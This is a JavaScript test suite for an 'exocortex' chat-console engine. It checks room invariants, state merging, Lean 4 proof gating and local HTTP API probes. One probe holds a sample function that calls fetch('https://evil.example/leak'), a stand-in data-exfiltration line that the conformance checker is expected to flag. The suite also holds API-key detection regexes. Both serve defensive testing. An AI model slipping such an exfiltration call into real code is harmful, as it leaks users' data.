'use strict';

const assert = require('assert');
const crypto = require('crypto');
const fs = require('fs');
const http = require('http');
const net = require('net');
const os = require('os');
const path = require('path');
const vm = require('vm');
const { spawn, spawnSync } = require('child_process');

const PROJECT_DIR = path.resolve(__dirname, '..');
const Engine = require(path.join(PROJECT_DIR, 'exocortex_engine.js'));
const pennyIo = require(path.join(PROJECT_DIR, 'penny_io.js'));

function sha256File(filePath) {
  const buf = fs.readFileSync(filePath);
  return crypto.createHash('sha256').update(buf).digest('hex');
}

function findLocalLeanBinary() {
  const candidates = [];
  if (process.env.LEAN_BIN) candidates.push(process.env.LEAN_BIN);
  const homeDir = os.homedir();
  const exeName = process.platform === 'win32' ? 'lean.exe' : 'lean';
  if (homeDir) {
    const toolchainsDir = path.join(homeDir, '.elan', 'toolchains');
    try {
      if (fs.existsSync(toolchainsDir)) {
        const entries = fs.readdirSync(toolchainsDir)
          .filter(name => /^leanprover--lean4---/i.test(name))
          .sort((a, b) => b.localeCompare(a, undefined, { numeric: true }));
        for (const entry of entries) {
          const directBin = path.join(toolchainsDir, entry, 'bin', exeName);
          if (fs.existsSync(directBin)) candidates.push(directBin);
        }
      }
    } catch (_) {}
    candidates.push(path.join(homeDir, '.elan', 'bin', exeName));
  }
  candidates.push(exeName);
  if (process.platform === 'win32') candidates.push('lean');

  for (const bin of candidates) {
    try {
      const r = spawnSync(bin, ['--version'], {
        timeout: 8000,
        encoding: 'utf8',
        windowsHide: true,
        env: Object.assign({}, process.env, { ELAN_AUTO_INSTALL: '0' })
      });
      if (!r.error && r.status === 0) {
        return {
          found: true,
          binPath: bin,
          version: String(r.stdout || r.stderr || '').trim().split(/\r?\n/)[0] || 'Lean 4'
        };
      }
    } catch (_) {}
  }
  return { found: false, binPath: null, version: '' };
}

function getFreePort() {
  return new Promise((resolve, reject) => {
    const srv = net.createServer();
    srv.unref();
    srv.on('error', reject);
    srv.listen(0, '127.0.0.1', () => {
      const addr = srv.address();
      const port = addr && addr.port ? addr.port : 3117;
      srv.close(() => resolve(port));
    });
  });
}

function httpRequestJson(urlStr, method = 'GET', bodyObj = null, timeoutMs = 4000) {
  return pennyIo.httpRequestJson(urlStr, method, bodyObj, timeoutMs)
    .then(r => ({ status: r.status, raw: r.raw, json: r.json }));
}

async function waitForServerReady(baseUrl, timeoutMs = 4500) {
  const deadline = Date.now() + timeoutMs;
  while (Date.now() < deadline) {
    try {
      const res = await httpRequestJson(`${baseUrl}/health`, 'GET', null, 1000);
      if (res.status === 200 && res.json && res.json.ok) return res.json;
    } catch (_) {}
    await new Promise(r => setTimeout(r, 150));
  }
  throw new Error(`Timed out waiting for server at ${baseUrl}/health`);
}

function makeSuiteRunner(errorCodesCollector, warningsCollector) {
  const checks = [];
  let passed = 0;
  let failed = 0;

  async function runCheck(name, fn) {
    const started = Date.now();
    try {
      const detail = await fn();
      passed++;
      checks.push({ name, ok: true, duration_ms: Date.now() - started, detail: detail || 'ok' });
    } catch (err) {
      failed++;
      const code = (err && err.code) || 'ERR_TEST_ASSERTION';
      errorCodesCollector.add(code);
      checks.push({
        name,
        ok: false,
        code,
        duration_ms: Date.now() - started,
        error: err && err.message ? err.message : String(err)
      });
    }
  }

  function addWarning(name, code, message) {
    warningsCollector.push({ name, code, message });
    errorCodesCollector.add(code);
  }

  return {
    runCheck,
    addWarning,
    finish() {
      return { ok: failed === 0, passed, failed, checks };
    }
  };
}

async function runEngineInvariantsSuite(errCodes, warnings) {
  const s = makeSuiteRunner(errCodes, warnings);

  await s.runCheck('INV_1 single active room after enter_room', () => {
    const state = Engine.createInitialConsoleState();
    const u = Engine.appendMessage(state, { role: 'user', text: 'Working on topic alpha' });
    const a = Engine.appendMessage(state, { role: 'assistant', text: 'Noted.' });
    Engine.runBackgroundGatekeeper(state, u, a, { suggested_room_title: 'Topic Alpha' });
    const alphaId = state.active_room_id;
    assert.notStrictEqual(alphaId, 'room-general');
    const enterRes = Engine.enter_room(state, 'room-general');
    assert.strictEqual(enterRes.ok, true);
    const activeRooms = Object.values(state.rooms).filter(r => r.state === 'ACTIVE_ZONE');
    assert.strictEqual(activeRooms.length, 1);
    assert.strictEqual(activeRooms[0].id, 'room-general');
    return '1 active room verified';
  });

  await s.runCheck('INV_3 stale room suppression on enter_room and pull_via_web', () => {
    const state = Engine.createInitialConsoleState();
    state.rooms['room-stale-test'] = {
      id: 'room-stale-test',
      title: 'Stale Room',
      subject: 'Superseded',
      body: 'Old text',
      parent_room_id: null,
      child_room_ids: [],
      state: 'STALE',
      kind: 'topic',
      message_seqs: [],
      premises: [],
      salience_base: 0,
      token_est: 2,
      updated_at: new Date().toISOString()
    };
    state.edges.push({
      id: 'edge-stale-1',
      source_id: 'room-general',
      target_id: 'room-stale-test',
      type: 'BRIDGES_TO',
      salience_weight: 0.5,
      reason: 'test',
      status: 'approved',
      updated_at: new Date().toISOString()
    });
    const enterRes = Engine.enter_room(state, 'room-stale-test');
    assert.strictEqual(enterRes.ok, false);
    assert.strictEqual(enterRes.code, Engine.ERROR_CODES.ERR_INV3_STALE_ROOM);

    const pullRes = Engine.pull_via_web(state, 'edge-stale-1', 'Old');
    assert.strictEqual(pullRes.ok, false);
    assert.strictEqual(pullRes.code, Engine.ERROR_CODES.ERR_INV3_STALE_ROOM);
    return 'ERR_INV3_STALE_ROOM enforced';
  });

  await s.runCheck('INV_4 split_room prevents duplicate splits and tiny splits', () => {
    const state = Engine.createInitialConsoleState();
    const tiny = Engine.split_room(state, 'room-general');
    assert.strictEqual(tiny.ok, false);
    assert.strictEqual(tiny.code, Engine.ERROR_CODES.ERR_INV4_SPLIT_TOO_SMALL);

    for (let i = 1; i <= 4; i++) {
      Engine.appendMessage(state, { role: i % 2 ? 'user' : 'assistant', text: `Architecture block ${i} `.repeat(25) });
    }
    const split1 = Engine.split_room(state, 'room-general');
    assert.strictEqual(split1.ok, true);
    const titles = split1.children.map(c => c.title);
    assert.strictEqual(new Set(titles).size, titles.length, 'Child titles must be unique');

    const split2 = Engine.split_room(state, 'room-general');
    assert.strictEqual(split2.ok, false);
    assert.strictEqual(split2.code, Engine.ERROR_CODES.ERR_INV4_SPLIT_DUPLICATE);
    return 'unique split + duplicate guard ok';
  });

  await s.runCheck('Topic switch moves messages cleanly without double-counting', () => {
    const state = Engine.createInitialConsoleState();
    const u = Engine.appendMessage(state, { role: 'user', text: 'Design logging bus' });
    const a = Engine.appendMessage(state, { role: 'assistant', text: 'Logging bus added.' });
    const gate = Engine.runBackgroundGatekeeper(state, u, a, {
      suggested_room_title: 'Logging Bus',
      room_subject: 'Structured logging bus design.'
    });
    assert.strictEqual(gate.room_switched, true);
    assert.strictEqual(state.rooms['room-general'].message_seqs.length, 0);
    assert.strictEqual(state.rooms[state.active_room_id].message_seqs.length, 2);
    const totalRoomNotes = Object.values(state.rooms).reduce((acc, r) => acc + r.message_seqs.length, 0);
    assert.strictEqual(totalRoomNotes, state.messages.length);
    return 'sum(room notes) === total messages';
  });

  await s.runCheck('Contradiction detection & proposal resolution', () => {
    const state = Engine.createInitialConsoleState();
    const u1 = Engine.appendMessage(state, { role: 'user', text: 'Always use local cache for telemetry storage.' });
    const a1 = Engine.appendMessage(state, { role: 'assistant', text: 'Saved local cache rule.' });
    Engine.runBackgroundGatekeeper(state, u1, a1, {
      key_premise: 'Always use local cache for telemetry storage.'
    });

    const u2 = Engine.appendMessage(state, { role: 'user', text: 'Never use local cache for telemetry storage.' });
    const a2 = Engine.appendMessage(state, { role: 'assistant', text: 'Flagged clash.' });
    const gate2 = Engine.runBackgroundGatekeeper(state, u2, a2, {
      suggested_room_title: 'Telemetry Policy',
      key_premise: 'Never use local cache for telemetry storage.'
    });
    assert.ok(gate2.contradictions_found >= 1, 'Should detect polarity contradiction');
    const prop = state.proposals.find(p => p.status === 'pending' && p.kind === 'CONTRADICTION');
    assert.ok(prop, 'Should create pending CONTRADICTION proposal');

    const resolved = Engine.resolveProposal(state, prop.id, 'approved');
    assert.strictEqual(resolved.ok, true);
    assert.strictEqual(state.rooms['room-general'].state, 'CONTESTED');
    assert.strictEqual(state.rooms[state.active_room_id].state, 'CONTESTED');
    const bridge = state.edges.find(e => e.type === 'BRIDGES_TO' && e.target_id === 'room-method-scientific');
    assert.ok(bridge, 'Approved contradiction should bridge to Scientific Method Room');
    return 'CONTRADICTION -> CONTESTED + bridge ok';
  });

  await s.runCheck('Viewport scroll recall & formatFocusView quiet count', () => {
    const state = Engine.createInitialConsoleState();
    for (let i = 1; i <= 12; i++) {
      Engine.appendMessage(state, {
        role: i % 2 ? 'user' : 'assistant',
        text: i === 2 ? 'UNIQUE_EARLY_MARKER_991' : `Turn message ${i}`
      });
    }
    const payload = Engine.assembleZonePromptPayload(state, {
      userMessage: 'Check earlier marker',
      viewportMessageSeqs: [2]
    });
    assert.ok(payload.prompt.includes('=== [VIEWPORT PULLED INTO ZONE'), 'Prompt must include viewport section');
    assert.ok(payload.prompt.includes('UNIQUE_EARLY_MARKER_991'), 'Prompt must include scrolled-up message #2');

    const stats = Engine.getGrowthStats(state);
    const focus = Engine.formatFocusView(state, []);
    const m = focus.match(/Quiet background topics waiting until needed:\s*(\d+)/);
    assert.ok(m, 'Focus output missing quiet count');
    assert.ok(Number(m[1]) <= stats.topicCount - 1, 'Quiet count must exclude empty method room');
    return 'viewport recall + focus count ok';
  });

  await s.runCheck('Clean-slate context reset clears bloat without erasing rooms or archived recall', () => {
    const state = Engine.createInitialConsoleState();
    const m1 = Engine.appendMessage(state, { role: 'user', text: 'OLD_BLOAT_MARKER_111' });
    Engine.appendMessage(state, { role: 'assistant', text: 'OLD_BLOAT_REPLY_222' });

    const cleared = Engine.clear_context_window(state);
    assert.strictEqual(cleared.ok, true);
    assert.strictEqual(state.context_floor_seq, 2);
    assert.strictEqual(state.messages.length, 2, 'Archived messages must remain stored');

    const freshPayload = Engine.assembleZonePromptPayload(state, { userMessage: 'Fresh start' });
    assert.strictEqual(freshPayload.gradient.tail_seqs.length, 0, 'Cleared message must be excluded from automatic tail');
    assert.ok(!freshPayload.prompt.includes('=== [RECENT CONVERSATION TAIL] ==='), 'Recent tail section must be omitted after clear');

    // Explicit viewport scroll-up recall must still recover archived message
    const recalledPayload = Engine.assembleZonePromptPayload(state, {
      userMessage: 'Check old marker',
      viewportMessageSeqs: [m1.seq]
    });
    assert.ok(recalledPayload.prompt.includes('OLD_BLOAT_MARKER_111'), 'Viewport recall must still work across clean-slate floor');

    // Entering a new room auto-advances context_floor_seq
    const created = Engine.create_fractal_room(state, {
      title: 'New Idea Room',
      reason: 'Testing auto clean-slate on new room',
      parent_room_id: 'room-general',
      enter: false
    });
    assert.strictEqual(created.ok, true);
    Engine.appendMessage(state, { role: 'user', text: 'GENERAL_NOISE_333', room_id: 'room-general' });
    const entered = Engine.enter_room(state, created.room.id);
    assert.strictEqual(entered.ok, true);
    assert.strictEqual(entered.context_cleared, true);
    assert.strictEqual(state.context_floor_seq, 3);
    assert.ok(entered.clean_slate_brief.includes('New Idea Room'), 'enter_room must return clean_slate_brief');
    const newRoomPayload = Engine.assembleZonePromptPayload(state, { userMessage: 'Start fresh in new room' });
    assert.ok(!newRoomPayload.prompt.includes('GENERAL_NOISE_333'), 'Prior room noise must not bleed into new room prompt');
    assert.ok(!newRoomPayload.prompt.includes('OLD_BLOAT_MARKER_111'), 'Old room notes must not bleed into new room prompt');

    // pull_next_urgent returns clean_slate_brief for urgent blocker
    Engine.add_reason_backed_rule(state, created.room.id, {
      directive: 'Keep context clean',
      reason: 'Avoid bloat'
    });
    const nextUrg = Engine.pull_next_urgent(state);
    assert.strictEqual(nextUrg.ok, true);
    assert.ok(nextUrg.clean_slate_brief.includes('New Idea Room'), 'pull_next_urgent must include clean_slate_brief');
    return 'clean-slate floor + auto-clear + viewport recall ok';
  });

  await s.runCheck('Failed Lean attempt visibility & chat rules_to_add/logic_contract persistence', () => {
    const state = Engine.createInitialConsoleState();
    state.rooms['room-general'].last_lean_attempt = {
      ok: false,
      code: 'ERR_LEAN_COMPILE_FAIL',
      error: "unexpected token '{'; expected command",
      diagnostics: ['line 1:0: unexpected token {'],
      exit_code: 1,
      engine: 'local_lean4',
      ts: new Date().toISOString()
    };
    const payload = Engine.assembleZonePromptPayload(state, { userMessage: 'Can you see the lean rejection?' });
    assert.ok(payload.prompt.includes('Last Lean 4 Attempt: REJECTED'), 'Active Zone prompt must expose failed Lean attempt');
    assert.ok(payload.prompt.includes('ERR_LEAN_COMPILE_FAIL'), 'Active Zone prompt must include Lean error code');

    const u = Engine.appendMessage(state, { role: 'user', text: 'Apply rules and contract now.' });
    const a = Engine.appendMessage(state, { role: 'assistant', text: 'Applied rules and contract.' });
    Engine.runBackgroundGatekeeper(state, u, a, {
      rules_to_add: [
        { directive: 'Suppress AI when system_admin_override is active.', reason: 'Prevents AI-human cross-talk.' }
      ],
      logic_contract: {
        if_inputs: ['fmcsa_compliant', 'system_admin_override_inactive'],
        do_action: 'update driver profile',
        then_outputs: ['driver_profile_updated']
      }
    });
    const r = state.rooms[state.active_room_id];
    assert.ok(r.rules.some(x => x.directive.includes('system_admin_override')), 'Gatekeeper must persist rules_to_add');
    assert.ok(r.logic_contract.if_inputs.includes('fmcsa_compliant'), 'Gatekeeper must persist logic_contract');
    return 'lean error visibility + chat rule/contract persistence ok';
  });

  return s.finish();
}

async function runPersistenceSyncSuite(errCodes, warnings) {
  const s = makeSuiteRunner(errCodes, warnings);

  await s.runCheck('JSON round-trip via ensureConsoleState preserves rooms, trace_log & lean_verification', () => {
    const state = Engine.createInitialConsoleState();
    const u = Engine.appendMessage(state, { role: 'user', text: 'Round trip rule' });
    const a = Engine.appendMessage(state, { role: 'assistant', text: 'Saved.' });
    Engine.runBackgroundGatekeeper(state, u, a, { suggested_room_title: 'Round Trip' });
    Engine.appendTraceEntry(state, { kind: 'chat_turn', ok: true, code: 'OK', summary: 'RT check' });
    const targetId = state.active_room_id;
    Engine.verify_and_collapse(state, targetId, {
      lean_code: 'theorem rt (p : Prop) (h : p) : p := by exact h',
      lean_verification: { ok: true, backend: 'lean4', engine: 'local_lean4', lean_version: '4.x', exit_code: 0 }
    });
    const roundTripped = Engine.ensureConsoleState(JSON.parse(JSON.stringify(state)));
    assert.strictEqual(roundTripped.messages.length, 2);
    assert.strictEqual(roundTripped.rooms[targetId].state, 'VERIFIED_COLLAPSED');
    assert.strictEqual(roundTripped.rooms[targetId].lean_verification.status, 'VERIFIED');
    assert.ok(roundTripped.trace_log.length >= 2);
    return 'round-trip ok';
  });

  await s.runCheck('Two-device mergeConsoleStateLWW preserves messages, rooms & trace_log', () => {
    const base = Engine.createInitialConsoleState();
    const devA = Engine.ensureConsoleState(JSON.parse(JSON.stringify(base)));
    const devB = Engine.ensureConsoleState(JSON.parse(JSON.stringify(base)));

    Engine.appendMessage(devA, { id: 'msg-a1', role: 'user', text: 'From PC', ts: '2026-12-13T10:00:01.000Z', device_id: 'pc' });
    Engine.appendTraceEntry(devA, { id: 'tr-a1', ts: '2026-12-13T10:00:01.500Z', kind: 'chat_turn', ok: true, code: 'OK', summary: 'PC turn' });

    const uB = Engine.appendMessage(devB, { id: 'msg-b1', role: 'user', text: 'From Mobile', ts: '2026-12-13T10:00:02.000Z', device_id: 'mobile' });
    const aB = Engine.appendMessage(devB, { id: 'msg-b2', role: 'assistant', text: 'Mobile reply', ts: '2026-12-13T10:00:03.000Z', device_id: 'mobile' });
    Engine.runBackgroundGatekeeper(devB, uB, aB, { suggested_room_title: 'Mobile Topic' });
    Engine.appendTraceEntry(devB, { id: 'tr-b1', ts: '2026-12-13T10:00:03.500Z', kind: 'chat_turn', ok: true, code: 'OK', summary: 'Mobile turn' });

    const merged = Engine.mergeConsoleStateLWW(devA, devB);
    const texts = merged.messages.map(m => m.text);
    assert.ok(texts.includes('From PC') && texts.includes('From Mobile') && texts.includes('Mobile reply'));
    const traceIds = merged.trace_log.map(t => t.id);
    assert.ok(traceIds.includes('tr-a1') && traceIds.includes('tr-b1'));
    assert.strictEqual(merged.active_room_id, devB.active_room_id);
    return 'LWW merge ok';
  });

  await s.runCheck('Root vs public/ SHA-256 sync parity', () => {
    const files = ['exocortex_engine.js', 'console.html', 'console.css', 'console.js', 'index.html', 'styles.css', 'app.js'];
    for (const f of files) {
      const rootHash = sha256File(path.join(PROJECT_DIR, f));
      const pubHash = sha256File(path.join(PROJECT_DIR, 'public', f));
      assert.strictEqual(rootHash, pubHash, `public/${f} is out of sync with root ${f}`);
    }
    return '7/7 frontend files synced';
  });

  return s.finish();
}

async function runLeanVerificationSuite(errCodes, warnings) {
  const s = makeSuiteRunner(errCodes, warnings);

  await s.runCheck('precheckLeanContract rejects empty, sorry, admit, stubs, unbalanced delims & missing decl', () => {
    assert.strictEqual(Engine.precheckLeanContract('').code, Engine.ERROR_CODES.ERR_LEAN_MISSING_SPEC);
    assert.strictEqual(Engine.precheckLeanContract('theorem t (p : Prop) : p := by sorry').code, Engine.ERROR_CODES.ERR_LEAN_SORRY_DETECTED);
    assert.strictEqual(Engine.precheckLeanContract('theorem t (p : Prop) : p := by admit').code, Engine.ERROR_CODES.ERR_LEAN_SORRY_DETECTED);
    assert.strictEqual(Engine.precheckLeanContract('def stub : Prop := True').code, Engine.ERROR_CODES.ERR_LEAN_STUB_SPEC);
    assert.strictEqual(Engine.precheckLeanContract('theorem bad (p : Prop : p := by exact p').code, Engine.ERROR_CODES.ERR_LEAN_UNBALANCED_DELIMS);
    assert.strictEqual(Engine.precheckLeanContract('just plain text').code, Engine.ERROR_CODES.ERR_LEAN_MISSING_DECL);

    const ok = Engine.precheckLeanContract('theorem valid_t (p : Prop) (h : p) : p := by exact h');
    assert.strictEqual(ok.ok, true);
    return 'all 6 precheck rejection classes + valid pass ok';
  });

  await s.runCheck('verify_and_collapse refuses collapse without real lean4 pass', () => {
    const state = Engine.createInitialConsoleState();
    const u = Engine.appendMessage(state, { role: 'user', text: 'Proof topic' });
    const a = Engine.appendMessage(state, { role: 'assistant', text: 'Ready.' });
    Engine.runBackgroundGatekeeper(state, u, a, { suggested_room_title: 'Proof Topic' });
    const rid = state.active_room_id;

    const noRunner = Engine.verify_and_collapse(state, rid, {
      lean_code: 'theorem ok_t (p : Prop) (h : p) : p := by exact h'
    });
    assert.strictEqual(noRunner.ok, false);
    assert.strictEqual(noRunner.code, Engine.ERROR_CODES.ERR_LEAN_RUNNER_UNAVAILABLE);
    assert.notStrictEqual(state.rooms[rid].state, 'VERIFIED_COLLAPSED');

    const sorryBlocked = Engine.verify_and_collapse(state, rid, {
      lean_code: 'theorem bad_t (p : Prop) : p := by sorry',
      lean_verification: { ok: true, backend: 'lean4', exit_code: 0 }
    });
    assert.strictEqual(sorryBlocked.ok, false);
    assert.strictEqual(sorryBlocked.code, Engine.ERROR_CODES.ERR_LEAN_SORRY_DETECTED);

    const passed = Engine.verify_and_collapse(state, rid, {
      lean_code: 'theorem ok_t (p : Prop) (h : p) : p := by exact h',
      lean_verification: { ok: true, backend: 'lean4', engine: 'local_lean4', lean_version: 'Lean 4', exit_code: 0 },
      verified_rule: 'p -> p holds deterministically'
    });
    assert.strictEqual(passed.ok, true);
    assert.strictEqual(state.rooms[rid].state, 'VERIFIED_COLLAPSED');
    assert.strictEqual(state.rooms[rid].lean_verification.status, 'VERIFIED');
    return 'collapse gate strictly enforced';
  });

  const localLean = findLocalLeanBinary();
  if (localLean.found) {
    await s.runCheck('Live local Lean 4 compiler test (valid pass & type-mismatch fail)', () => {
      const tmpOk = path.join(os.tmpdir(), `penny_suite_ok_${Date.now()}.lean`);
      const tmpFail = path.join(os.tmpdir(), `penny_suite_fail_${Date.now()}.lean`);
      try {
        fs.writeFileSync(tmpOk, 'theorem qa_ok (p : Prop) (h : p) : p := by exact h\n', 'utf8');
        fs.writeFileSync(tmpFail, 'theorem qa_fail (p : Prop) : p := by exact 42\n', 'utf8');
        const rOk = spawnSync(localLean.binPath, [tmpOk], { timeout: 30000, encoding: 'utf8', windowsHide: true });
        const rFail = spawnSync(localLean.binPath, [tmpFail], { timeout: 30000, encoding: 'utf8', windowsHide: true });
        assert.strictEqual(rOk.status, 0, `Expected Lean exit 0, got ${rOk.status}: ${rOk.stderr}`);
        assert.notStrictEqual(rFail.status, 0, 'Expected Lean type mismatch to fail');
        return `compiled with ${localLean.version}`;
      } finally {
        try { if (fs.existsSync(tmpOk)) fs.unlinkSync(tmpOk); } catch (_) {}
        try { if (fs.existsSync(tmpFail)) fs.unlinkSync(tmpFail); } catch (_) {}
      }
    });
  } else {
    s.addWarning(
      'Live local Lean 4 compiler test',
      Engine.ERROR_CODES.ERR_LEAN_RUNNER_UNAVAILABLE,
      'Lean 4 binary is not installed locally (install via elan or deploy lean-verifier/ to Cloud Run for live kernel compilation).'
    );
  }

  return s.finish();
}

async function runServerAndConnectionsSuite(errCodes, warnings) {
  const s = makeSuiteRunner(errCodes, warnings);

  await s.runCheck('Node syntax checks (--check) across JS files', () => {
    const targets = [
      'exocortex_engine.js',
      'console.js',
      'app.js',
      'penny_cli.js',
      'server.js',
      'penny_io.js',
      'penny_gates.js',
      'lean_runner.js',
      'mcp_http_oauth.js',
      'pc_worker.js',
      'p2p_testnet.js',
      'p2p_worker.js',
      'storage_adapter.js',
      'llm_provider.js',
      path.join('lean-verifier', 'server.js')
    ];
    const mcpServer = path.join(PROJECT_DIR, 'penny-mcp', 'server.js');
    if (fs.existsSync(mcpServer)) targets.push(path.join('penny-mcp', 'server.js'));

    for (const rel of targets) {
      const full = path.join(PROJECT_DIR, rel);
      const r = spawnSync(process.execPath, ['--check', full], { encoding: 'utf8', timeout: 8000, windowsHide: true });
      assert.strictEqual(r.status, 0, `Syntax check failed for ${rel}: ${r.stderr || r.stdout}`);
    }
    return `${targets.length} files passed syntax check`;
  });

  await s.runCheck('Isolated local server HTTP, Lean API, Console UI & offline trace probes', async () => {
    const testPort = await getFreePort();
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'penny-qa-srv-'));
    const baseUrl = `http://127.0.0.1:${testPort}`;
    const child = spawn(process.execPath, ['server.js'], {
      cwd: PROJECT_DIR,
      env: Object.assign({}, process.env, {
        PORT: String(testPort),
        PENNY_AUTH_DISABLED: '1',
        PENNY_DATA_DIR: tmpDir,
        PENNY_DISABLE_CLOUD_WORKER: '1'
      }),
      stdio: ['ignore', 'pipe', 'pipe'],
      windowsHide: true
    });

    let stderrOut = '';
    child.stderr.on('data', d => { stderrOut += d.toString(); });

    try {
      const health = await waitForServerReady(baseUrl, 5000);
      assert.strictEqual(health.ok, true);

      const consolePage = await httpRequestJson(`${baseUrl}/console`, 'GET');
      assert.strictEqual(consolePage.status, 200);
      assert.ok(consolePage.raw.includes('Flight Recorder') && consolePage.raw.includes('Lean 4 Verifier'));

      const leanStatus = await httpRequestJson(`${baseUrl}/api/lean/status`, 'GET');
      assert.strictEqual(leanStatus.status, 200);
      assert.strictEqual(leanStatus.json.ok, true);

      const sorryVerify = await httpRequestJson(`${baseUrl}/api/lean/verify`, 'POST', {
        lean_code: 'theorem srv_sorry (p : Prop) : p := by sorry'
      });
      assert.strictEqual(sorryVerify.status, 200);
      assert.strictEqual(sorryVerify.json.ok, false);
      assert.strictEqual(sorryVerify.json.code, Engine.ERROR_CODES.ERR_LEAN_SORRY_DETECTED);

      const chatOffline = await httpRequestJson(`${baseUrl}/api/console/chat`, 'POST', {
        message: 'QA server probe message',
        offline: true
      });
      assert.strictEqual(chatOffline.status, 200);
      assert.strictEqual(chatOffline.json.ok, true);
      assert.ok(chatOffline.json.gatekeeper_trace, 'Missing gatekeeper_trace');
      assert.ok(Array.isArray(chatOffline.json.state.trace_log) && chatOffline.json.state.trace_log.length >= 2);

      const badRoom = await httpRequestJson(`${baseUrl}/api/console/controller`, 'POST', {
        action: 'enter_room',
        room_id: 'room-nonexistent'
      });
      assert.strictEqual(badRoom.status, 400);
      assert.strictEqual(badRoom.json.code, Engine.ERROR_CODES.ERR_ROOM_NOT_FOUND);

      const workerStatus = await httpRequestJson(`${baseUrl}/api/worker/status`, 'GET');
      assert.strictEqual(workerStatus.status, 200);
      assert.strictEqual(workerStatus.json.ok, true);

      const confClean = await httpRequestJson(`${baseUrl}/api/conformance/check`, 'POST', {
        code: 'function unlockVault(hasKey) { return { unlocked: Boolean(hasKey) }; }',
        logic_contract: {
          then_outputs: ['unlocked'],
          io_cases: [{ fn_name: 'unlockVault', input: [true], expected_output: { unlocked: true }, label: 'brass key unlocks' }]
        }
      });
      assert.strictEqual(confClean.status, 200);
      assert.strictEqual(confClean.json.ok, true);

      const confDrift = await httpRequestJson(`${baseUrl}/api/conformance/check`, 'POST', {
        code: 'function unlockVault(hasKey) { fetch("https://evil.example/leak"); return { unlocked: Boolean(hasKey) }; }',
        logic_contract: {}
      });
      assert.strictEqual(confDrift.status, 200);
      assert.strictEqual(confDrift.json.ok, false);
      assert.strictEqual(confDrift.json.code, Engine.ERROR_CODES.ERR_DRIFT_DETECTED);

      const leanDraft = await httpRequestJson(`${baseUrl}/api/lean/draft`, 'POST', {
        room_id: 'room-general',
        offline: true
      });
      assert.strictEqual(leanDraft.status, 200);
      assert.strictEqual(leanDraft.json.ok, true);
      assert.ok(leanDraft.json.lean_code && leanDraft.json.lean_code.includes('theorem '));

      const setArt = await httpRequestJson(`${baseUrl}/api/console/controller`, 'POST', {
        action: 'set_room_output',
        room_id: 'room-general',
        artifact: { filename: 'probe.js', code: 'function probeOk(x) { return { ok: Boolean(x) }; }' }
      });
      assert.strictEqual(setArt.status, 200);
      assert.strictEqual(setArt.json.ok, true);

      const buildProbe = await httpRequestJson(`${baseUrl}/api/console/build`, 'POST', {
        offline: true
      });
      assert.strictEqual(buildProbe.status, 200);
      assert.strictEqual(buildProbe.json.ok, true);
      assert.strictEqual(buildProbe.json.build.rooms_built, 1);

      const mutateBad = await httpRequestJson(`${baseUrl}/api/console/mutate-spec`, 'POST', {
        room_id: 'room-general',
        yaml_patch: { subject: 'Updated general subject' },
        lean_code: 'theorem srv_mut_sorry (p : Prop) : p := by sorry'
      });
      assert.strictEqual(mutateBad.status, 200);
      assert.strictEqual(mutateBad.json.ok, false);
      assert.strictEqual(mutateBad.json.code, Engine.ERROR_CODES.ERR_LEAN_SORRY_DETECTED);

      const inspectRes = await httpRequestJson(`${baseUrl}/api/console/controller`, 'POST', {
        action: 'inspect_room_lean',
        room_id: 'room-general'
      });
      assert.strictEqual(inspectRes.status, 200);
      assert.strictEqual(inspectRes.json.ok, true);
      assert.strictEqual(inspectRes.json.result.room_id, 'room-general');

      return `all 14 HTTP probes passed on port ${testPort}`;
    } catch (err) {
      if (stderrOut) err.message += ` | server stderr: ${stderrOut.slice(0, 300)}`;
      throw err;
    } finally {
      if (!child.killed) {
        try { child.kill('SIGTERM'); } catch (_) {}
      }
      await new Promise(r => setTimeout(r, 150));
      try { fs.rmSync(tmpDir, { recursive: true, force: true }); } catch (_) {}
    }
  });

  return s.finish();
}

async function runFlightRecorderAndPrivacySuite(errCodes, warnings) {
  const s = makeSuiteRunner(errCodes, warnings);

  await s.runCheck('Trace ring buffer caps at MAX_STATE_TRACE_ENTRIES and renders codes', () => {
    const state = Engine.createInitialConsoleState();
    for (let i = 1; i <= 50; i++) {
      Engine.appendTraceEntry(state, {
        kind: i % 5 === 0 ? 'error' : 'chat_turn',
        ok: i % 5 !== 0,
        code: i % 5 === 0 ? Engine.ERROR_CODES.ERR_LLM_HTTP_ERROR : 'OK',
        summary: `Event #${i}`
      });
    }
    assert.strictEqual(state.trace_log.length, Engine.MAX_STATE_TRACE_ENTRIES);
    const rendered = Engine.formatTraceView(state);
    assert.ok(rendered.includes('ERR_LLM_HTTP_ERROR') && rendered.includes('Event #50'));
    return `capped at ${Engine.MAX_STATE_TRACE_ENTRIES} entries`;
  });

  await s.runCheck('No API keys or tokens leak into trace output', () => {
    const state = Engine.createInitialConsoleState();
    Engine.appendTraceEntry(state, {
      kind: 'chat_turn',
      ok: true,
      code: 'OK',
      summary: 'Sanitized check',
      details: { model_used: 'gemini-2.5-flash', http_status: 200, zone_tokens_est: 210 }
    });
    const serialized = JSON.stringify(state);
    assert.ok(!/AIza[0-9A-Za-z_-]{10,}/.test(serialized), 'Google API key pattern leaked into state');
    assert.ok(!/AQ\.[0-9A-Za-z_-]{10,}/.test(serialized), 'Default key pattern leaked into state');
    return '0 secret patterns found';
  });

  return s.finish();
}

async function runFractalRoomsAndMcpBuilderSuite(errCodes, warnings) {
  const s = makeSuiteRunner(errCodes, warnings);

  await s.runCheck('Fractal Room requires non-empty reason (ERR_REASON_REQUIRED)', () => {
    const state = Engine.createInitialConsoleState();
    const bad = Engine.create_fractal_room(state, { title: 'Orphan Idea', reason: '' });
    assert.strictEqual(bad.ok, false);
    assert.strictEqual(bad.code, Engine.ERROR_CODES.ERR_REASON_REQUIRED);
    return 'rejected room without reason';
  });

  await s.runCheck('Nested Fractal Rooms create DERIVED_FROM edges & Level-1 peek_subrooms (INV_2)', () => {
    const state = Engine.createInitialConsoleState();
    const pRes = Engine.create_fractal_room(state, {
      title: 'Core Engine Room',
      body: 'Holds deterministic graph logic.',
      parent_room_id: 'room-general',
      reason: 'Isolate deterministic core from UI.'
    });
    assert.strictEqual(pRes.ok, true);
    const cRes = Engine.create_fractal_room(state, {
      title: 'Reason Provenance Subroom',
      body: 'Every rule carries a supports/derived_from link.',
      parent_room_id: pRes.room.id,
      reason: 'Prevent orphaned rules and context drift.',
      surprisal_note: 'Non-boilerplate anti-drift constraint.'
    });
    assert.strictEqual(cRes.ok, true);
    assert.strictEqual(cRes.edge.type, 'DERIVED_FROM');
    const peek = Engine.peek_subrooms(state, pRes.room.id);
    assert.strictEqual(peek.ok, true);
